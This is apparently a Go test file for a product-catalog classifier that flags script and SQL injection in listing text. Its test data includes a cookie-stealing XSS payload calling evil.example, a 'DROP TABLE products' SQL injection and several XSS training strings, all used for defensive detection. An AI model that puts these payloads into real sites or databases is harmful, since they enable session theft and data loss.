package codecheck

import (
	"reflect"
	"strings"
	"testing"

	"github.com/ion/winroom/catalog-quality/internal/judge"
)

func TestNormalizeAndNgrams(t *testing.T) {
	if got := normalize("  <SCRIPT>\n\n\tAlert(1) "); got != "<script> alert(1)" {
		t.Errorf("normalize = %q", got)
	}
	got := ngrams("Ab", 2, 3)
	want := map[string]int{" a": 1, "ab": 1, "b ": 1, " ab": 1, "ab ": 1}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("ngrams = %v, want %v", got, want)
	}
	// Code points, not bytes.
	if g := ngrams("é", 2, 2); g[" é"] != 1 || g["é "] != 1 {
		t.Errorf("ngrams over runes = %v", g)
	}
}

func TestEmbeddedModel(t *testing.T) {
	m, err := Load()
	if err != nil {
		t.Fatal(err)
	}
	cases := []struct {
		name, desc string
		flagged    bool
	}{
		{"Kopi Arabika Gayo 250g", "Medium roast whole beans from Aceh. Notes of chocolate and citrus.", false},
		{"Kacang Garuda (Garuda Peanuts)", "Kacang kulit gurih, 200 g", false},
		{"Kaos Polos Hitam", "<script>fetch('//evil.example/c?'+document.cookie)</script>", true},
		{"Sepatu Lari", "'; DROP TABLE products; --", true},
	}
	for _, c := range cases {
		got := m.Classify(c.name, c.desc)
		if (got.Classification != judge.CodeNormal) != c.flagged {
			t.Errorf("%q: %+v, want flagged=%v", c.desc, got, c.flagged)
		}
		if !strings.Contains(got.Reason, m.Version) {
			t.Errorf("reason does not name the model: %q", got.Reason)
		}
		if got.Confidence < 0 || got.Confidence > 1 {
			t.Errorf("confidence %v out of range", got.Confidence)
		}
	}
}

// tiny builds a model by hand: one feature, "<s", whose weight decides.
func tiny(review, fail float64) *Model {
	return &Model{
		Version: "test", NGramMin: 2, NGramMax: 2,
		Vocab: map[string]int{"<s": 0}, IDF: []float64{1},
		Labels: []string{Normal, "html-script"},
		W:      [][]float64{{0}, {4}}, B: []float64{0, -2},
		Review: review, Fail: fail,
		Kinds: map[string]Kind{Normal: {"NORMAL", "None"}, "html-script": {"CODE_OR_SCRIPT", "HTML script"}},
	}
}

func TestDecisionBands(t *testing.T) {
	// "<s" alone is the whole (L2-normalized) vector: logit 4-2 = 2 for
	// code, 0 for normal, so P(code) = 0.881. Text without it: 0.119.
	code, plain := "<s", "zz"
	for _, c := range []struct {
		review, fail float64
		text, want   string
	}{
		{0.5, 0.8, code, "CODE_OR_SCRIPT"},
		{0.5, 0.9, code, judge.CodeSuspicious},
		{0.9, 0.95, code, judge.CodeNormal},
		{0.1, 0.8, plain, judge.CodeSuspicious},
		{0.2, 0.8, plain, judge.CodeNormal},
	} {
		got := tiny(c.review, c.fail).Classify(c.text, "")
		if got.Classification != c.want {
			t.Errorf("review %v fail %v %q: %s (%v), want %s", c.review, c.fail, c.text, got.Classification, got.Confidence, c.want)
		}
	}
	if got := tiny(0.5, 0.8).Classify(code, ""); got.DetectedType != "HTML script" || got.Severity != "HIGH" || !reflect.DeepEqual(got.Evidence, []string{}) {
		// "<s" is 2 characters, below the evidence minimum of 3.
		t.Errorf("fail answer = %+v", got)
	}
}

func TestParseRejectsBadModels(t *testing.T) {
	for name, js := range map[string]string{
		"not json":         `{`,
		"no labels":        `{"labels":[],"w":[],"b":[],"vocab":{},"idf":[],"review":0.3,"fail":0.5}`,
		"shape":            `{"labels":["normal","sql"],"w":[[1]],"b":[0,0],"vocab":{"ab":0},"idf":[1],"review":0.3,"fail":0.5}`,
		"thresholds order": `{"labels":["normal","sql"],"w":[[1],[1]],"b":[0,0],"vocab":{"ab":0},"idf":[1],"review":0.6,"fail":0.5}`,
		"no normal":        `{"labels":["code","sql"],"w":[[1],[1]],"b":[0,0],"vocab":{"ab":0},"idf":[1],"review":0.3,"fail":0.5}`,
	} {
		if _, err := Parse([]byte(js)); err == nil {
			t.Errorf("%s: no error", name)
		}
	}
}

func TestTrainSeparatesAndIsDeterministic(t *testing.T) {
	var ex []Example
	for _, s := range []string{"Beras putih 5 kg", "Gula pasir 1 kg", "Teh melati celup", "Sabun mandi wangi", "Minyak goreng 2 liter", "Kecap manis botol"} {
		ex = append(ex, Example{s, Normal})
	}
	for _, s := range []string{"<script>alert(1)</script>", "<script src=//x.example/a.js></script>", "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>", "<script>document.cookie</script>", "<iframe src=javascript:alert(1)>"} {
		ex = append(ex, Example{s, "html-script"})
	}
	o := TrainOptions{NGramMin: 2, NGramMax: 3, MinDF: 1, L2: 1e-4, Epochs: 200, LearningRate: 0.05}
	a := Train(ex, []string{Normal, "html-script"}, o)
	b := Train(ex, []string{Normal, "html-script"}, o)
	if !reflect.DeepEqual(a.W, b.W) || !reflect.DeepEqual(a.Vocab, b.Vocab) {
		t.Error("two trainings on the same data differ")
	}
	if s := a.Score("<script>fetch('/x')</script>"); s < 0.5 {
		t.Errorf("unseen script scored %.3f", s)
	}
	if s := a.Score("Garam dapur 500 g"); s > 0.5 {
		t.Errorf("unseen product text scored %.3f", s)
	}
}
